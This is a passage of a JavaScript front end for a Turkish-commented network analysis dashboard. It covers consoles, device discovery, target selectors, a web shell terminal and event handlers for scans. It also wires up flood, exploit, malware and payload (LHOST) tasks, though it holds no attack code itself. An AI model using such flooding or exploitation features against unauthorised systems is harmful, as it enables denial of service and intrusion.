// ══════════════════════════════════════════════════════════════════════════════
// NetAnalyzer PRO — app.js  (index.erb ID'lerine göre yeniden yazıldı)
// ══════════════════════════════════════════════════════════════════════════════
'use strict';

// ── STATE ────────────────────────────────────────────────────────────────────
let ws            = null;
let network       = null;
let devices       = [];
let packets       = [];
let protoStats    = {};
let pingHistory   = [];
let trafficData   = { labels: [], vals: [] };
let charts        = {};
let activeTasks   = {};
let currentNmapProfile = 'quick';
let floodJobId    = null;
let floodTimer    = null;
let continuousPingTimer = null;
let currentVulnTask = null;
let currentAuxTask  = null;
let currentExploitTask = null;
let currentRemoteTask = null;
let currentSecurityTask = null;
let currentThreatTask = null;
let deviceUsageHistory = [];
let deviceUsageTimer = null;

// ── UTILS ────────────────────────────────────────────────────────────────────
const $ = id => document.getElementById(id);
const setText  = (id, v) => { const e=$(id); if(e) e.textContent = v??'--'; };
const setVal   = (id, v) => { const e=$(id); if(e) e.value = v??''; };
const setHTML  = (id, v) => { const e=$(id); if(e) e.innerHTML = v; };
const setStyle = (id, p, v) => { const e=$(id); if(e) e.style[p]=v; };
const setProgress = (id, pct) => { const e=$(id); if(e) e.style.width=Math.min(100,Math.max(0,pct))+'%'; };

function fmt(bytes) {
  if(bytes<1024) return bytes+' B';
  if(bytes<1048576) return (bytes/1024).toFixed(1)+' KB';
  return (bytes/1048576).toFixed(1)+' MB';
}
function fmtUptime(sec) {
  const h=Math.floor(sec/3600), m=Math.floor((sec%3600)/60), s=sec%60;
  return `${h}h ${m}m ${s}s`;
}
function esc(s) {
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}
function now() {
  return new Date().toLocaleTimeString('tr-TR',{hour12:false});
}

async function api(path, opts={}) {
  try {
    const r = await fetch(path, {
      method: opts.method||'GET',
      headers: opts.body ? {'Content-Type':'application/json'} : {},
      body: opts.body ? JSON.stringify(opts.body) : undefined
    });
    return await r.json();
  } catch(e) {
    clog('system', `API error: ${path} — ${e.message}`, 'err');
    return null;
  }
}

function btn(id, loading=false) {
  const el=$(id); if(!el) return;
  el.disabled = loading;
  if(loading && !el._orig) el._orig = el.innerHTML;
  el.innerHTML = loading
    ? '<span class="sp"></span> Running...'
    : (el._orig||el.innerHTML);
  if(!loading) el._orig = null;
}

function stopBtn(id, disabled) {
  const el=$(id); if(el) el.disabled = disabled;
}

async function cancelTask(taskId) {
  if(!taskId) return { status:'not_found', task_id:null };
  return await api(`/api/tasks/${encodeURIComponent(taskId)}`, {method:'DELETE'}) || { status:'error' };
}

// ── CONSOLE LOG ──────────────────────────────────────────────────────────────
// index.erb'deki console id'leri:
// nmap-console, ping-console, port-console, http-console,
// trace-console, dns-console, sec-console
function clog(tool, msg, type='info') {
  const row = document.createElement('div');
  row.className = 'con-line ' + type;
  row.innerHTML = `<span class="con-ts">${now()}</span><span style="color:var(--td);margin-right:6px">[${esc(tool)}]</span>${esc(String(msg))}`;

  // Her zaman event-box'a yaz
  const eb = $('event-box-content');
  if(eb) {
    const item = document.createElement('div');
    item.className = `event-item ${type==='err'?'error':type==='warn'?'warning':type==='ok'?'device':'info'}`;
    item.innerHTML = `<div class="event-time">${now()}</div><div class="event-msg">[${esc(tool)}] ${esc(String(msg))}</div>`;
    const placeholder = eb.querySelector('.dim');
    if(placeholder) placeholder.remove();
    eb.insertBefore(item, eb.firstChild);
    while(eb.children.length > 100) eb.removeChild(eb.lastChild);
    // Event box'ı göster
    const box = $('event-box');
    if(box) box.style.display = 'block';
  }

  // Tool-spesifik console
  const map = {
    'nmap':'nmap-console', 'port_scanner':'nmap-console',
    'ping':'ping-console', 'port':'port-console',
    'http':'http-console', 'http_tester':'http-console',
    'traceroute':'trace-console',
    'dns':'dns-console',
    'security':'sec-console', 'security_scorer':'sec-console',
    'threat_intel':'sec-console', 'firewall':'sec-console'
  };
  const cid = map[tool];
  if(cid) {
    const c = $(cid);
    if(c) {
      const empty = c.querySelector('.con-empty');
      if(empty) empty.remove();
      c.appendChild(row.cloneNode(true));
      c.scrollTop = c.scrollHeight;
      while(c.children.length > 300) c.removeChild(c.firstChild);
    }
  }
}

window.consoleClear = function(id) {
  const c=$(id);
  if(c) c.innerHTML = '<div class="con-empty" style="text-align:center;padding:20px;color:var(--td)">Cleared</div>';
};

// ── EVENT BOX (Draggable + Collapsible + Closable) ───────────
window.toggleEventBoxVisibility = function() {
  const box = $('event-box');
  if (!box) return;
  if (box.style.display === 'none') {
    box.style.display = '';
    box.classList.remove('closed');
    localStorage.setItem('eventbox_closed', 'false');
  } else {
    box.style.display = 'none';
    box.classList.add('closed');
    localStorage.setItem('eventbox_closed', 'true');
  }
};

window.toggleEventBox = function() {
  const box = $('event-box');
  if (!box) return;
  box.classList.toggle('collapsed');
  const icon = $('event-box-toggle-icon');
  if (icon) icon.textContent = box.classList.contains('collapsed') ? '▶' : '─';
};

function initEventBox() {
  const box = $('event-box');
  const header = $('event-box-header');
  const closeBtn = $('event-box-close-btn');
  const toggleBtn = $('event-box-toggle-icon');
  if (!box || !header) return;

  // Close button
  if (closeBtn) {
    closeBtn.addEventListener('click', function(e) {
      e.stopPropagation();
      box.style.display = 'none';
      box.classList.add('closed');
      localStorage.setItem('eventbox_closed', 'true');
    });
  }

  // Toggle collapse
  if (toggleBtn) {
    toggleBtn.addEventListener('click', function(e) {
      e.stopPropagation();
      window.toggleEventBox();
    });
  }

  // Restore state from localStorage
  if (localStorage.getItem('eventbox_closed') === 'true') {
    box.style.display = 'none';
  } else {
    box.style.display = '';
  }

  // ── Drag (pointer events) ──
  let dragActive = false;
  let dragStartX, dragStartY, dragOrigX, dragOrigY;

  function onDragStart(e) {
    if (closeBtn && closeBtn.contains(e.target)) return;
    if (toggleBtn && toggleBtn.contains(e.target)) return;
    // Allow drag on entire header
    if (!header.contains(e.target)) return;
    dragActive = true;
    var rect = box.getBoundingClientRect();
    dragOrigX = rect.left;
    dragOrigY = rect.top;
    dragStartX = e.clientX;
    dragStartY = e.clientY;
    box.classList.add('dragging');
    if (e.preventDefault) e.preventDefault();
  }

  function onDragMove(e) {
    if (!dragActive) return;
    var dx = e.clientX - dragStartX;
    var dy = e.clientY - dragStartY;
    box.style.left = (dragOrigX + dx) + 'px';
    box.style.top = (dragOrigY + dy) + 'px';
    box.style.right = 'auto';
  }

  function onDragEnd() {
    if (!dragActive) return;
    dragActive = false;
    box.classList.remove('dragging');
    localStorage.setItem('eventbox_left', box.style.left);
    localStorage.setItem('eventbox_top', box.style.top);
  }

  // Mouse events on header (full width)
  header.addEventListener('mousedown', onDragStart);
  document.addEventListener('mousemove', onDragMove);
  document.addEventListener('mouseup', onDragEnd);

  // Touch events
  header.addEventListener('touchstart', function(e) {
    var t = e.touches[0];
    onDragStart({ target: e.target, clientX: t.clientX, clientY: t.clientY, preventDefault: function() { e.preventDefault(); } });
  }, { passive: true });
  document.addEventListener('touchmove', function(e) {
    var t = e.touches[0];
    onDragMove({ clientX: t.clientX, clientY: t.clientY });
  }, { passive: true });
  document.addEventListener('touchend', onDragEnd, { passive: true });

  // Restore saved position
  var savedLeft = localStorage.getItem('eventbox_left');
  var savedTop = localStorage.getItem('eventbox_top');
  if (savedLeft && savedTop) {
    box.style.left = savedLeft;
    box.style.top = savedTop;
    box.style.right = 'auto';
  }
}

// ── NAV SCROLL ─────────────────────────────────────────────────
function initNavScroll() {
  const nav = document.querySelector('nav');
  if (!nav) return;

  // Scroll with mouse wheel
  nav.addEventListener('wheel', function(e) {
    if (nav.scrollWidth > nav.clientWidth) {
      nav.scrollLeft += e.deltaY;
      e.preventDefault();
    }
  }, { passive: false });

  // Restore scroll position
  var savedScroll = localStorage.getItem('nav_scroll');
  if (savedScroll) nav.scrollLeft = parseInt(savedScroll);
  nav.addEventListener('scroll', function() {
    localStorage.setItem('nav_scroll', nav.scrollLeft);
  });
}

// ── TAB NAVIGATION ───────────────────────────────────────────────────────────
function initTabs() {
  document.querySelectorAll('.tab').forEach(tab => {
    tab.addEventListener('click', () => {
      document.querySelectorAll('.tab').forEach(t => t.classList.remove('on'));
      document.querySelectorAll('.page').forEach(p => p.classList.remove('on'));
      tab.classList.add('on');
      const page = $('p-' + tab.dataset.tab);
      if(page) page.classList.add('on');
    });
  });
}

// ── WEBSOCKET ────────────────────────────────────────────────────────────────
function connectWS() {
  const proto = location.protocol==='https:' ? 'wss:' : 'ws:';
  ws = new WebSocket(`${proto}//${location.host}/ws`);

  ws.onopen = () => clog('system','WebSocket bağlandı','ok');

  ws.onmessage = ev => {
    try { handleWS(JSON.parse(ev.data)); } catch(e) {}
  };

  ws.onclose = () => {
    clog('system','WS kesildi — yeniden bağlanıyor...','warn');
    setTimeout(connectWS, 3000);
  };
  ws.onerror = () => {};
}

function handleWS(msg) {
  const {event, data} = msg;
  switch(event) {
    case 'network_discovered':
    case 'network_ready':
      updateNetworkDisplay(data.network || data); break;
    case 'devices_updated':
    case 'devices_ready':
      updateDeviceList(data.devices || data); break;
    case 'alert':
      addAlert(data); break;
    case 'packet_captured':
      addPacket(data); break;
    case 'capture_started':
      handleCaptureStarted(data); break;
    case 'capture_stopped':
      handleCaptureStopped(data); break;
    case 'capture_error':
      handleCaptureError(data); break;
    case 'network_event':
      addNetworkEvent(data); break;
    case 'nmap_complete':
    case 'nmap_cancelled':
    case 'nmap_error':
    case 'nmap_progress':
    case 'nmap_port_found':
    case 'nmap_audit':
      handleNmapWS(event, data); break;
    case 'portscan_progress':
      clog('port',`Port ${data.current_port} tarandı (${data.scanned||0}/${data.total||0})`,'info'); break;
    case 'portscan_port_found':
      clog('port',`Port ${data.port} açık (${data.service||'unknown'})`,'ok'); break;
    case 'portscan_complete':
      renderPortResults(data.results||data);
      btn('port-btn',false);
      const psb=$('port-stop-btn'); if(psb) psb.disabled=true;
      currentPortScan=null;
      break;
    case 'bandwidth_result':
      handleBandwidthResult(data); break;
    case 'flood_progress':
      handleFloodProgress(data); break;
    case 'flood_complete':
      handleFloodComplete(data); break;
    case 'flood_cancelled':
      handleFloodCancelled(data); break;
    case 'exploit_progress':
      handleExploitProgress(data); break;
    case 'exploit_complete':
      handleExploitComplete(data); break;
    case 'exploit_cancelled':
      handleExploitCancelled(data); break;
    case 'remote_stage':
      handleRemoteStage(data); break;
    case 'remote_scan_complete':
      handleRemoteComplete(data); break;
    case 'remote_scan_cancelled':
      handleRemoteCancelled(data); break;
    case 'vuln_scan_complete':
      handleVulnComplete(data); break;
    case 'vuln_progress':
    case 'vuln_finding':
      handleVulnWS(event, data); break;
    case 'vuln_cancelled':
      handleVulnCancelled(data); break;
    case 'vuln_deep_progress':
      handleDeepProgress(data); break;
    case 'vuln_deep_complete':
      handleDeepComplete(data); break;
    case 'vuln_deep_cancelled':
      handleDeepCancelled(data); break;
    case 'tool_complete':
      handleToolComplete(data); break;
    case 'tool_cancelled':
      handleToolCancelled(data); break;
    case 'dr_event':
      handleDrEvent(data); break;
    case 'dr_complete':
      handleDrComplete(data); break;
    case 'dr_cancelled':
      handleDrCancelled(data); break;
    case 'impact_progress':
      handleImpactProgress(data); break;
    case 'impact_complete':
      handleImpactComplete(data); break;
    case 'impact_cancelled':
      handleImpactCancelled(data); break;
    case 'malware_progress':
      handleMalwareProgress(data); break;
    case 'malware_complete':
      handleMalwareComplete(data); break;
    case 'malware_cancelled':
      handleMalwareCancelled(data); break;
    case 'msf_complete':
    case 'aux_complete':
      handleAuxComplete(data); break;
    case 'aux_progress':
      handleAuxProgress(data); break;
    case 'aux_port_found':
      handleAuxPortFound(data); break;
    case 'msf_cancelled':
      handleAuxCancelled(data); break;
    case 'security_result':
      handleSecurityResult(data); break;
    case 'security_cancelled':
      handleSecurityCancelled(data); break;
    case 'threat_result':
      handleThreatResult(data); break;
    case 'threat_cancelled':
      handleThreatCancelled(data); break;
    case 'nessus_step':
      handleNessusStep(data); break;
    case 'nessus_progress':
      handleNessusProgress(data); break;
    case 'nessus_complete':
      handleNessusComplete(data); break;
    case 'nessus_cancelled':
      handleNessusCancelled(data); break;
    case 'nessus_error':
      handleNessusError(data); break;
    case 'assets_progress':
      handleAssetsProgress(data); break;
    case 'assets_complete':
      handleAssetsComplete(data); break;
    case 'assets_cancelled':
      handleAssetsCancelled(data); break;
    case 'assets_error':
      handleAssetsError(data); break;
    case 'compliance_progress':
      handleComplianceProgress(data); break;
    case 'compliance_complete':
      handleComplianceComplete(data); break;
    case 'compliance_cancelled':
      handleComplianceCancelled(data); break;
    case 'compliance_error':
      handleComplianceError(data); break;
    case 'task_done':
    case 'task_stopped':
      delete activeTasks[data.task_id]; refreshTaskCount(); break;
    case 'log':
      clog(data.tool||'system', data.message, data.type||'info'); break;
    case 'stability_done':
      clog('stability',`Uptime: ${data.uptime_percent}% | Drops: ${data.drops}`,'info'); break;
    case 'scan_completed':
      if(data.network) updateNetworkDisplay(data.network);
      if(data.devices) updateDeviceList(data.devices.devices||[]); break;
  }
}

// ── WEB TERMINAL ─────────────────────────────────────────────────────────────
let termWS = null;
let termHistory = [];
let termHistIdx = 0;

function termStatus(text, kind) {
  const el = document.querySelector('.terminal-status');
  if(!el) return;
  el.textContent = text;
  el.style.color = kind === 'ok' ? 'var(--g)' : kind === 'err' ? 'var(--r)' : 'var(--td)';
}

function termAppend(text) {
  const out = $('terminal-output');
  if(!out) return;
  out.textContent += text;
  out.scrollTop = out.scrollHeight;
}

window.connectTerminal = function(force) {
  if(termWS && (termWS.readyState === 0 || termWS.readyState === 1) && !force) return;
  if(termWS) { try { termWS.onclose = null; termWS.close(); } catch(e) {} }

  termAppend('\r\n[*] Terminal bağlantısı kuruluyor...\r\n');
  termStatus('Bağlanıyor...', 'warn');

  const proto = location.protocol === 'https:' ? 'wss:' : 'ws:';
  try {
    termWS = new WebSocket(`${proto}//${location.host}/terminal`);
  } catch(e) {
    termStatus('WS açılamadı', 'err');
    termAppend(`\r\n[Hata: ${e.message}]\r\n`);
    return;
  }

  termWS.onopen = () => termStatus('Shell başlatılıyor...', 'warn');

  termWS.onmessage = ev => {
    let msg;
    try { msg = JSON.parse(ev.data); } catch(e) { termAppend(ev.data); return; }
    if(msg.event === 'ready') {
      termStatus(msg.message || 'Bağlı', 'ok');
      termAppend(`\r\n[${msg.message || 'Terminal hazır'}]\r\n`);
      const btn = $('terminal-stop-btn');
      if(btn) btn.disabled = false;
      const input = $('terminal-input');
      if(input) input.focus();
    } else if(msg.event === 'output') {
      termAppend(msg.data || '');
    } else if(msg.event === 'error') {
      termStatus(msg.message || 'Hata', 'err');
      termAppend(`\r\n[Hata: ${msg.message || 'bilinmiyor'}]\r\n`);
    } else if(msg.event === 'closed') {
      termStatus(msg.message || 'Kapatıldı', 'warn');
      termAppend(`\r\n[${msg.message || 'Terminal kapatıldı'}]\r\n`);
      const btn = $('terminal-stop-btn');
      if(btn) btn.disabled = true;
    }
  };

  termWS.onclose = () => {
    termStatus('Bağlantı kapalı', 'warn');
    const btn = $('terminal-stop-btn');
    if(btn) btn.disabled = true;
  };
  termWS.onerror = () => termStatus('WS hatası', 'err');
};

window.clearTerminal = function() {
  const out = $('terminal-output');
  if(out) out.textContent = '';
};

window.stopTerminal = function() {
  if(termWS && termWS.readyState === 1) {
    try { termWS.send(JSON.stringify({ stop: true })); } catch(e) {}
    setTimeout(() => { try { termWS.close(); } catch(e) {} }, 250);
  } else if(termWS) {
    try { termWS.close(); } catch(e) {}
  }
  termStatus('Durduruldu', 'warn');
  const btn = $('terminal-stop-btn');
  if(btn) btn.disabled = true;
  clog('terminal', 'Terminal durduruldu', 'info');
};

function initTerminalInput() {
  const input = $('terminal-input');
  if(!input || input.dataset.bound) return;
  input.dataset.bound = '1';

  input.addEventListener('keydown', e => {
    if(e.key === 'Enter') {
      e.preventDefault();
      const cmd = input.value;
      if(cmd.trim()) { termHistory.push(cmd); termHistIdx = termHistory.length; }
      input.value = '';
      if(termWS && termWS.readyState === 1) {
        termWS.send(JSON.stringify({ input: cmd + '\n' }));
      } else {
        termAppend('\r\n[Terminal bağlı değil — Yeniden Bağlan]\r\n');
      }
    } else if(e.key === 'ArrowUp') {
      e.preventDefault();
      if(termHistIdx > 0) { termHistIdx--; input.value = termHistory[termHistIdx] || ''; }
    } else if(e.key === 'ArrowDown') {
      e.preventDefault();
      if(termHistIdx < termHistory.length - 1) { termHistIdx++; input.value = termHistory[termHistIdx] || ''; }
      else { termHistIdx = termHistory.length; input.value = ''; }
    }
  });

  const tab = document.querySelector('[data-tab="terminal"]');
  if(tab) tab.addEventListener('click', () => {
    if(!termWS || termWS.readyState === 2 || termWS.readyState === 3) window.connectTerminal();
    setTimeout(() => { input.focus(); }, 120);
  });
}

// ── METRICS POLL ─────────────────────────────────────────────────────────────
function monitorSourceLabel(source) {
  const key = String(source || '').toLowerCase();
  const labels = {
    vuln: 'Vuln taraması',
    nmap: 'Nmap',
    portscan: 'Port taraması',
    security_scan: 'Güvenlik taraması',
    alerts: 'Alarmlar'
  };
  return labels[key] || (source ? String(source) : 'bilinmiyor');
}

function monitorTimeLabel(value) {
  if(!value) return '--';
  const d = new Date(value);
  return isNaN(d.getTime()) ? String(value) : d.toLocaleString('tr-TR', {hour12:false});
}

function monitorCapReason(reason) {
  const raw = String(reason || '').trim();
  if(!raw) return 'confirmed bulgu nedeniyle';
  return raw.replace(/_/g, '-') + ' bulgu nedeniyle';
}

function monitorGradeClass(grade) {
  return ({A:'tlan', B:'tgw', C:'twarn', D:'tdanger', F:'tdanger'})[grade] || 'tgw';
}

function monitorGradeSuffix(grade) {
  return grade === 'A' ? "'ya" : "'ye";
}

async function pollMetrics() {
  const data = await api('/api/metrics');
  if(!data) return;

  // Header stats (index.erb ID'leri)
  setText('h-pkts',   data.packets_total||0);
  setText('h-hosts',  data.devices||0);
  setText('h-alerts', data.alerts||0);

  // Threat score - monitor page. En az bir gerçek tarama (Nmap/Ports/Vuln)
  // tamamlanmadan skor hesaplanmaz; "henüz değerlendirilmedi" gösterilir.
  const gradeTag = $('sec-grade');
  const counts = $('sec-counts');
  const capLine = $('sec-grade-cap');
  const sourceLine = $('sec-source-time');
  const cveWarningLine = $('sec-cve-warning');
  if(data.evaluated === true) {
    const threat = Number(data.threat_score)||0;
    const security = data.security_score == null ? 100-threat : Number(data.security_score)||0;
    setText('sec-score', security);
    setProgress('sec-bar', security);
    const secBar = $('sec-bar');
    if(secBar) secBar.style.background = threat>60?'var(--r)':threat>30?'var(--w)':'var(--g)';
    setText('sec-threat-label', 'Threat Level');

    const grade = data.grade ? String(data.grade) : '';
    if(gradeTag) {
      if(grade) {
        gradeTag.textContent = `Grade ${grade}`;
        gradeTag.className = `tag ${monitorGradeClass(grade)}`;
        gradeTag.style.display = 'inline-block';
      } else {
        gradeTag.style.display = 'none';
      }
    }
    if(counts) {
      if(typeof data.confirmed_count === 'number' && typeof data.potential_count === 'number') {
        setText('sec-confirmed-count', data.confirmed_count);
        setText('sec-potential-count', data.potential_count);
        counts.style.display = 'inline';
      } else {
        counts.style.display = 'none';
      }
    }
    if(capLine) {
      const capped = grade && data.numeric_grade && grade !== String(data.numeric_grade);
      if(capped) {
        capLine.textContent = `Not ${grade}${monitorGradeSuffix(grade)} sabitlendi: ${monitorCapReason(data.grade_cap_reason)}`;
        capLine.style.display = 'block';
      } else {
        capLine.textContent = '';
        capLine.style.display = 'none';
      }
    }
    if(sourceLine) {
      if(data.score_source || data.score_at) {
        const src = monitorSourceLabel(data.score_source);
        const target = data.score_target ? ` (${data.score_target})` : '';
        sourceLine.textContent = `Kaynak: ${src}${target} · ${monitorTimeLabel(data.score_at)}`;
        sourceLine.style.display = 'block';
      } else {
        sourceLine.textContent = '';
        sourceLine.style.display = 'none';
      }
    }
    if(cveWarningLine) {
      if(data.cve_warning) {
        const code = data.cve_warning_code ? ` [${data.cve_warning_code}]` : '';
        cveWarningLine.textContent = `⚠ CVE veri kaynağı uyarısı${code}: ${data.cve_warning}`;
        cveWarningLine.style.display = 'block';
      } else {
        cveWarningLine.textContent = '';
        cveWarningLine.style.display = 'none';
      }
    }
  } else {
    setText('sec-score', 'henüz değerlendirilmedi');
    setProgress('sec-bar', 0);
    const secBar = $('sec-bar');
    if(secBar) secBar.style.background = 'var(--g)';
    if(gradeTag) gradeTag.style.display = 'none';
    if(counts) counts.style.display = 'none';
    if(capLine) { capLine.textContent = ''; capLine.style.display = 'none'; }
    if(sourceLine) { sourceLine.textContent = ''; sourceLine.style.display = 'none'; }
    if(cveWarningLine) { cveWarningLine.textContent = ''; cveWarningLine.style.display = 'none'; }
  }

  // Device count — monitor page
  setText('device-count', data.devices||0);

  // Traffic chart güncelle
  trafficData.labels.push(now());
  trafficData.vals.push(data.packets_total||0);
  if(trafficData.labels.length > 30) {
    trafficData.labels.shift(); trafficData.vals.shift();
  }
  updateTrafficChart();
}

function refreshTaskCount() {
  // task count h-alerts veya custom gösterge yok — sadece log
}

// ── NETWORK DISPLAY ──────────────────────────────────────────────────────────
// index.erb'deki network ID'leri:
// header: header-network-ip, header-gateway, header-device-count, header-interface
// monitor: net-my-ip, net-gateway-display, net-iface-display, net-subnet-display
// nmap: nmap-network-ip, nmap-gateway, nmap-subnet, nmap-target-sel
// vuln: vuln-my-ip, vuln-network, vuln-sel
// ping: ping-my-network, ping-gateway, ping-sel, ping-target
// port: port-my-network, port-sel
// sec: sec-my-network, sec-sel
// payload: payload-my-ip, payload-lhost

function updateNetworkDisplay(net) {
  if(!net) return;
  network = net;
  const ip    = net.ip    || '--';
  const gw    = net.gateway || '--';
  const iface = net.interface || '--';
  const cidr  = net.cidr  || 24;
  const netAddr = net.network || '--';
  const subnet  = net.subnet  || '--';
  const bcast   = net.broadcast || '--';

  // Header bar
  setText('header-network-ip',   ip);
  setText('header-gateway',      gw);
  setText('header-interface',    iface);

  // Monitor page
  setText('net-my-ip',           ip);
  setText('net-gateway-display', gw);
  setText('net-iface-display',   iface);
  setText('net-subnet-display',  `${netAddr}/${cidr}`);
  const statusBox = $('net-status-box');
  if(statusBox) statusBox.textContent = `✓ Network detected: ${ip}/${cidr} via ${iface}`;

  // Network page
  setVal('net-iface',    iface);
  setVal('net-myip',     ip);
  setVal('net-subnet',   subnet);
  setVal('net-range',    `${netAddr}/${cidr}`);
  setVal('net-gateway',  gw);
  setVal('net-broadcast', bcast);

  // Tool pages - network display
  setText('nmap-network-ip',  ip);
  setText('nmap-gateway',     gw);
  setText('nmap-subnet',      `${netAddr}/${cidr}`);
  setText('vuln-my-ip',       ip);
  setText('vuln-network',     netAddr);
  setText('ping-my-network',  ip);
  setText('ping-gateway',     gw);
  setText('port-my-network',  netAddr);
  setText('sec-my-network',   netAddr);
  setText('payload-my-ip',    ip);
  setVal('payload-lhost',     ip);

  // Aux/Exploit/Flood/Remote network display
  ['aux-my-network','exp-my-network','flood-my-network','remote-my-network'].forEach(id => setText(id, netAddr));

  // Network gelince hemen selector'ları doldur
  fillSelectors();
  drawTopologyMap();
  loadInterfaces();
}

async function loadInterfaces() {
  const sel=$('pkt-interface');
  if(!sel) return;
  try {
    const data=await api('/api/network/interfaces');
    const list=data?.interfaces||[];
    const active=data?.active_interface || list.find(i=>i.is_active||i.default_route)?.name || '';
    let html=`<option value="">Auto-detect${active?' ('+esc(active)+')':''}</option>`;
    list.forEach(i=>{
      const parts=[i.name];
      if(i.ips?.length) parts.push(i.ips.join(', '));
      if(i.default_route) parts.push('default');
      if(i.is_active) parts.push('active');
      html+=`<option value="${esc(i.name)}">${esc(parts.join(' — '))}</option>`;
    });
    sel.innerHTML=html;
    setText('iface-count', `${list.length} arayüz`);
    clog('capture',`Ağ arayüzleri yüklendi: ${list.map(i=>i.name).join(', ')||'yok'}`,'info');
    loadCaptureStatus();
  } catch(e) {
    clog('capture',`Arayüz listesi alınamadı: ${e.message}`,'err');
  }
}
window.loadInterfaces = loadInterfaces;

async function loadCaptureStatus() {
  const el=$('cap-status');
  if(!el) return;
  try {
    const s=await api('/api/capture/status');
    const backend=s?.backend || (s?.capabilities?.available||[])[0] || 'YOK';
    const text = s?.capturing
      ? `CANLI · ${backend} · ${s.interface||'default'}`
      : (s?.error ? `HATA · ${backend}` : `HAZIR · ${backend}`);
    el.textContent=text;
    el.style.color = s?.capturing ? 'var(--g)' : (s?.error ? 'var(--r)' : 'var(--w)');
    el.title=s?.capabilities?.message || s?.error || '';
    if(s?.error) clog('capture',s.error,'err');
    else if(s?.capabilities?.message && !s?.capabilities?.available?.length) clog('capture',s.capabilities.message,'warn');
  } catch(e) {
    el.textContent='HAZIRLIK HATASI';
    el.style.color='var(--r)';
  }
}
window.loadCaptureStatus = loadCaptureStatus;

function handleCaptureStarted(data) {
  const el=$('cap-status');
  if(el) {
    el.textContent=`CANLI · ${data.backend||'capture'} · ${data.interface||'default'}`;
    el.style.color='var(--g)';
  }
  clog('capture',`Gerçek yakalama başladı: ${data.backend} · ${data.interface||'default'}${data.filter?' · '+data.filter:''}`,'ok');
}
function handleCaptureStopped() {
  const el=$('cap-status');
  if(el) { el.textContent='DURDU'; el.style.color='var(--w)'; }
  clog('capture','Paket yakalama durduruldu','info');
}
function handleCaptureError(data) {
  const el=$('cap-status');
  if(el) { el.textContent='YAKALAMA HATASI'; el.style.color='var(--r)'; }
  clog('capture',`Yakalama hatası: ${data.error||'bilinmiyor'}`,'err');
}

// ── DEVICE LIST ──────────────────────────────────────────────────────────────
function updateDeviceList(devs) {
  if(!devs) return;
  devices = Array.isArray(devs) ? devs : Object.values(devs);
  const count = devices.length;

  setText('device-count',        count);
  setText('header-device-count', count);
  setText('exp-device-count',    count);
  setText('flood-device-count',  count);

  // Monitor devices table (index.erb: devices-tbody)
  const tbody = $('devices-tbody');
  if(tbody) {
    if(!count) {
      tbody.innerHTML = '<tr><td colspan="6" class="dim" style="text-align:center;padding:32px">No devices found. Click Discover Network.</td></tr>';
    } else {
      tbody.innerHTML = devices.map(d => `
        <tr>
          <td><span class="status-dot ${d.status==='active'?'status-online':'status-offline'}"></span></td>
          <td style="font-family:var(--mono);color:var(--c)">${esc(d.ip||'')}</td>
          <td style="font-family:var(--mono);font-size:10px;color:var(--td)">${esc(d.mac||'Unknown')}</td>
          <td style="font-family:var(--mono);font-size:11px">${esc(d.hostname||'--')}</td>
          <td><span class="tag ${d.type==='arp_discovered'?'tgw':'tlan'}">${esc(d.type||'unknown')}</span></td>
          <td><button class="btn bc" style="padding:5px 10px;font-size:9px" onclick="window.quickScan('${esc(d.ip)}')">Scan</button></td>
        </tr>
      `).join('');
    }
  }

  // Tüm select box'ları doldur
  fillSelectors();
  updateDeviceUsage();
  drawTopologyMap();
}

function fillSelectors() {
  const gw   = network?.gateway;
  const myIp = network?.ip;
  const net  = network?.network;
  const cidr = network?.cidr;

  let opts = '<option value="">-- Select Target --</option>';

  // Her zaman kendi IP ve gateway'i ekle
  if(myIp) opts += `<option value="${esc(myIp)}">${esc(myIp)} (This Machine)</option>`;
  if(gw)   opts += `<option value="${esc(gw)}">${esc(gw)} (Gateway/Modem)</option>`;
  if(net)  opts += `<option value="${esc(net)}/${cidr||24}">${esc(net)}/${cidr||24} (Entire Network)</option>`;

  // Keşfedilen cihazları ekle
  if(devices.length > 0) {
    opts += '<option disabled>──── Discovered Devices ────</option>';
    opts += devices.map(d =>
      `<option value="${esc(d.ip)}">${esc(d.ip)}${d.hostname ? ' — ' + esc(d.hostname) : ''}${d.mac ? ' [' + esc(d.mac) + ']' : ''}</option>`
    ).join('');
  } else {
    opts += '<option disabled>──── No devices scanned yet ────</option>';
  }

  // index.erb'deki tüm selector ID'leri
  ['nmap-target-sel','vuln-sel','ping-sel','port-sel',
   'trace-sel','sec-sel','aux-sel','exp-sel',
   'flood-sel','device-detail-sel'].forEach(id => {
    const el = $(id);
    if(el) el.innerHTML = opts;
  });
}

window.quickScan = function(ip) {
  // Nmap tab'ına git ve IP'yi doldur
  const tab = document.querySelector('[data-tab="nmap"]');
  if(tab) tab.click();
  setVal('nmap-target', ip);
};

// ── ALERTS ───────────────────────────────────────────────────────────────────
function addNetworkEvent(ev) {
  const eb = $('event-box-content');
  if(!eb) return;
  const item = document.createElement('div');
  const type = ev.type||'info';
  item.className = `event-item ${type.includes('error')?'error':type.includes('warn')?'warning':type.includes('device')?'device':'info'}`;
  item.innerHTML = `<div class="event-time">${now()}</div><div class="event-msg">${esc(ev.message||ev.type||'')}</div>`;
  const placeholder = eb.querySelector('.dim');
  if(placeholder) placeholder.remove();
  eb.insertBefore(item, eb.firstChild);
  while(eb.children.length > 100) eb.removeChild(eb.lastChild);
  const box = $('event-box');
  if(box) box.style.display = 'block';
}

function addAlert(alert) {
  const sev = alert.severity||'info';
  const div = document.createElement('div');
  div.className = `al al-${sev}`;
  div.innerHTML = `<div class="al-t">${esc(alert.title||'')}</div><div class="al-d">${esc(alert.detail||'')}${alert.recommendation?'<br><span style="color:var(--g)">→ '+esc(alert.recommendation)+'</span>':''}</div>`;
  const c = $('event-box-content');
  if(c) { c.insertBefore(div, c.firstChild); }
  const cnt = parseInt($('h-alerts')?.textContent||0)+1;
  setText('h-alerts', cnt);
}

// ── NETWORK DISCOVER ─────────────────────────────────────────────────────────
window.refreshNetwork = async function() {
  const spinner = $('net-spinner');
  const logEl = $('network-log');
  if(spinner) spinner.style.display='inline-block';
  if(logEl) logEl.textContent = '[*] Network discovery başlatılıyor...\n';
  clog('network','Ağ keşfi başlatılıyor...','info');

  try {
    const started = await api('/api/network/discover', {method:'POST', body:{}});
    if(logEl) logEl.textContent += `[*] Görev: ${started?.task_id||'--'}\n`;

    let attempts = 0;
    const timer = setInterval(async () => {
      attempts++;
      try {
        const [netRes, devs, tasks] = await Promise.all([
          api('/api/network'), api('/api/devices'), api('/api/tasks')
        ]);
        const net = netRes?.network || netRes || {};
